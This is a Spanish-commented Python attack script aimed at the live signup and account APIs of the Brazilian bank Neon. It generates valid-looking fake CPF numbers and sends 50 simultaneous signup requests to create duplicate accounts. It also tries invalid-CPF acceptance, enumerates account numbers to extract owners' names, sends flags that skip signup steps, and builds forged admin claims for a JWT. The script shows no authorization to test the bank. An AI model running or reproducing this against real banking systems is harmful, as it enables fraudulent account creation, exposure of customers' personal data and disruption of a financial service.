"""
🔥 NEON 0-DAY HUNTING
Pensamiento avanzado: Explotar lógica de registro bancario
"""

import requests
import asyncio
import aiohttp
import time
import json
from concurrent.futures import ThreadPoolExecutor

class Neon0DayHunter:
    """Cazador de 0-days en Neon"""
    
    def __init__(self):
        self.base_url = "https://www.neon.com.br"
        self.findings = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json',
            'Content-Type': 'application/json',
        })
    
    def generate_fake_cpf(self):
        """Generar CPF brasileño válido (para testing)"""
        import random
        
        # Generar 9 primeros dígitos
        cpf = [random.randint(0, 9) for _ in range(9)]
        
        # Calcular dígitos verificadores
        def calc_digit(cpf_partial, position):
            sum_val = sum([(len(cpf_partial) + 1 - i) * v for i, v in enumerate(cpf_partial)])
            digit = 11 - (sum_val % 11)
            return digit if digit < 10 else 0
        
        cpf.append(calc_digit(cpf, 10))
        cpf.append(calc_digit(cpf, 11))
        
        return ''.join(map(str, cpf))
    
    def zeroday_1_race_condition_signup(self):
        """0-DAY #1: Race Condition en Creación de Cuenta"""
        print("\n" + "="*70)
        print("💣 0-DAY #1: RACE CONDITION EN SIGNUP")
        print("="*70)
        print("\nConcepto: Crear múltiples cuentas simultáneamente con mismo CPF")
        print("Si falla: Múltiples cuentas = Critical")
        
        # Generar datos de prueba
        cpf = self.generate_fake_cpf()
        
        print(f"\n[*] CPF de prueba: {cpf}")
        print(f"[*] Lanzando 50 requests simultáneos...")
        
        signup_data = {
            'cpf': cpf,
            'email': f'test{int(time.time())}@test.com',
            'phone': '11999999999',
            'name': 'Test User'
        }
        
        async def attempt_signup():
            async with aiohttp.ClientSession() as session:
                try:
                    async with session.post(
                        f'{self.base_url}/api/v1/signup',
                        json=signup_data,
                        timeout=aiohttp.ClientTimeout(total=10)
                    ) as response:
                        return response.status
                except:
                    return None
        
        async def run_race():
            tasks = [attempt_signup() for _ in range(50)]
            results = await asyncio.gather(*tasks)
            return results
        
        try:
            results = asyncio.run(run_race())
            successes = [r for r in results if r and r in [200, 201]]
            
            print(f"\n  → {len(successes)} signups exitosos de 50 intentos")
            
            if len(successes) > 1:
                print(f"  🚨 CRÍTICO: RACE CONDITION ENCONTRADO!")
                print(f"     Se crearon {len(successes)} cuentas con mismo CPF")
                
                self.findings.append({
                    'type': '0-DAY: Race Condition en Signup',
                    'severity': 'CRITICAL',
                    'accounts_created': len(successes),
                    'cpf': cpf
                })
                
                return True
        
        except Exception as e:
            print(f"  ✗ Error: {str(e)[:100]}")
        
        return False
    
    def zeroday_2_cpf_validation_bypass(self):
        """0-DAY #2: Bypass de Validación de CPF"""
        print("\n" + "="*70)
        print("💣 0-DAY #2: CPF VALIDATION BYPASS")
        print("="*70)
        print("\nConcepto: Registrar cuenta con CPF inválido")
        
        invalid_cpfs = [
            '00000000000',  # Todos ceros
            '11111111111',  # Todos iguales
            '12345678901',  # Secuencial
            '111.111.111-11',  # Formato con todos iguales
            '000.000.000-00',  # Zeros formateado
        ]
        
        for cpf in invalid_cpfs:
            print(f"\n  Testing CPF: {cpf}")
            
            try:
                response = self.session.post(
                    f'{self.base_url}/api/v1/validate/cpf',
                    json={'cpf': cpf},
                    timeout=10
                )
                
                print(f"    Status: {response.status_code}")
                
                if response.status_code == 200:
                    data = response.json()
                    
                    if data.get('valid') == True:
                        print(f"    🚨 CRÍTICO: CPF INVÁLIDO ACEPTADO!")
                        
                        self.findings.append({
                            'type': '0-DAY: CPF Validation Bypass',
                            'severity': 'HIGH',
                            'invalid_cpf': cpf
                        })
                        
                        return True
                
                time.sleep(0.5)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
        
        return False
    
    def zeroday_3_account_number_enumeration(self):
        """0-DAY #3: Enumeración de Cuentas Bancarias"""
        print("\n" + "="*70)
        print("💣 0-DAY #3: BANK ACCOUNT ENUMERATION")
        print("="*70)
        print("\nConcepto: Enumerar cuentas bancarias válidas de usuarios")
        
        # Patrones de cuenta Neon
        # Formato típico: Agencia + Cuenta
        test_accounts = [
            {'agencia': '0001', 'conta': '000001-0'},
            {'agencia': '0001', 'conta': '000002-0'},
            {'agencia': '0001', 'conta': '000003-0'},
            {'agencia': '0001', 'conta': '123456-7'},
        ]
        
        print(f"\n[*] Probando enumeración de cuentas...")
        
        for account in test_accounts:
            print(f"\n  Testing: Ag {account['agencia']} - Conta {account['conta']}")
            
            try:
                response = self.session.post(
                    f'{self.base_url}/api/v1/account/validate',
                    json=account,
                    timeout=10
                )
                
                print(f"    Status: {response.status_code}")
                
                if response.status_code == 200:
                    data = response.json()
                    
                    # Si retorna nombre o información
                    if 'name' in data or 'owner' in data:
                        print(f"    🚨 IDOR: Información de cuenta expuesta!")
                        print(f"    Data: {str(data)[:100]}")
                        
                        self.findings.append({
                            'type': '0-DAY: Account Enumeration IDOR',
                            'severity': 'HIGH',
                            'account': account,
                            'exposed_data': data
                        })
                
                time.sleep(0.5)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
        
        return False
    
    def zeroday_4_business_logic_bypass(self):
        """0-DAY #4: Business Logic - Crear cuenta sin cuenta bancaria"""
        print("\n" + "="*70)
        print("💣 0-DAY #4: BUSINESS LOGIC BYPASS")
        print("="*70)
        print("\nConcepto: Completar signup sin proveer cuenta bancaria válida")
        
        # Intentar múltiples bypass
        bypass_attempts = [
            {'skip_bank_validation': True},
            {'has_bank_account': 'false'},  # String instead of bool
            {'bank_account': None},
            {'bank_account': ''},
            {'bank_account': 'undefined'},
            {'step': 99},  # Skip to final step
        ]
        
        for i, payload in enumerate(bypass_attempts, 1):
            print(f"\n  [{i}] Bypass attempt: {payload}")
            
            try:
                full_payload = {
                    'cpf': self.generate_fake_cpf(),
                    'email': f'test{int(time.time())}@test.com',
                    **payload
                }
                
                response = self.session.post(
                    f'{self.base_url}/api/v1/signup/complete',
                    json=full_payload,
                    timeout=10
                )
                
                print(f"    Status: {response.status_code}")
                
                if response.status_code in [200, 201]:
                    print(f"    🚨 BUSINESS LOGIC BYPASS!")
                    
                    self.findings.append({
                        'type': '0-DAY: Business Logic Bypass',
                        'severity': 'HIGH',
                        'bypass_method': payload
                    })
                    
                    return True
                
                time.sleep(0.5)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
        
        return False
    
    def zeroday_5_jwt_manipulation(self):
        """0-DAY #5: JWT Token Manipulation"""
        print("\n" + "="*70)
        print("💣 0-DAY #5: JWT TOKEN MANIPULATION")
        print("="*70)
        print("\nConcepto: Manipular JWT para elevar privilegios")
        
        print("\n[*] Iniciando signup para obtener JWT...")
        
        try:
            # Intentar signup parcial
            response = self.session.post(
                f'{self.base_url}/api/v1/signup/start',
                json={
                    'cpf': self.generate_fake_cpf(),
                    'email': f'test{int(time.time())}@test.com'
                },
                timeout=10
            )
            
            if response.status_code in [200, 201]:
                # Buscar JWT en respuesta
                data = response.json()
                
                if 'token' in data or 'jwt' in data:
                    token = data.get('token') or data.get('jwt')
                    
                    print(f"  ✓ JWT obtenido: {token[:50]}...")
                    
                    # Intentar decodear (sin verificar firma)
                    import base64
                    
                    try:
                        parts = token.split('.')
                        if len(parts) == 3:
                            payload = parts[1]
                            # Add padding
                            payload += '=' * (4 - len(payload) % 4)
                            decoded = base64.b64decode(payload)
                            
                            print(f"\n  Payload decoded: {decoded[:200]}")
                            
                            # Modificar claims
                            import json
                            claims = json.loads(decoded)
                            
                            print(f"\n  [*] Intentando manipular claims...")
                            
                            # Modificar role/permissions
                            manipulated_claims = claims.copy()
                            manipulated_claims['role'] = 'admin'
                            manipulated_claims['verified'] = True
                            
                            print(f"    Modified: {manipulated_claims}")
                    
                    except Exception as e:
                        print(f"  ✗ Error decoding: {str(e)[:50]}")
        
        except Exception as e:
            print(f"  ✗ Error: {str(e)[:100]}")
        
        return False
    
    def run_0day_hunt(self):
        """Ejecutar TODOS los 0-days"""
        print("\n💣 NEON 0-DAY HUNTING")
        print("="*70)
        print("Pensamiento: Más allá de lo que los creadores pensaron")
        print("="*70)
        
        techniques = [
            ('Race Condition en Signup', self.zeroday_1_race_condition_signup),
            ('CPF Validation Bypass', self.zeroday_2_cpf_validation_bypass),
            ('Account Enumeration', self.zeroday_3_account_number_enumeration),
            ('Business Logic Bypass', self.zeroday_4_business_logic_bypass),
            ('JWT Manipulation', self.zeroday_5_jwt_manipulation),
        ]
        
        for name, technique in techniques:
            print(f"\n{'='*70}")
            print(f"💣 Ejecutando: {name}")
            print(f"{'='*70}")
            
            success = technique()
            
            if success:
                print(f"\n✅ 0-DAY ENCONTRADO: {name}")
                break
            
            time.sleep(2)
        
        # RESUMEN
        print(f"\n\n{'='*70}")
        print(f"📊 RESUMEN 0-DAY HUNTING")
        print(f"{'='*70}")
        
        if self.findings:
            print(f"\n🚨 {len(self.findings)} 0-DAY(S) ENCONTRADO(S)!\n")
            
            for i, finding in enumerate(self.findings, 1):
                print(f"[{i}] {finding['type']}")
                print(f"    Severity: {finding['severity']}")
                for key, value in finding.items():
                    if key not in ['type', 'severity']:
                        print(f"    {key}: {value}")
                print()
            
            # Guardar
            with open('neon_0day_findings.json', 'w') as f:
                json.dump(self.findings, f, indent=2)
            
            print(f"💾 Guardado en: neon_0day_findings.json")
            print(f"\n🎯 REPORTAR INMEDIATAMENTE!")
            print(f"   Estos son 0-days verificables")
        
        else:
            print(f"\n✓ Todos los 0-days probados")
            print(f"  Neon tiene validaciones robustas")
            print(f"  Requiere testing autenticado más profundo")


def main():
    hunter = Neon0DayHunter()
    hunter.run_0day_hunt()


if __name__ == "__main__":
    main()
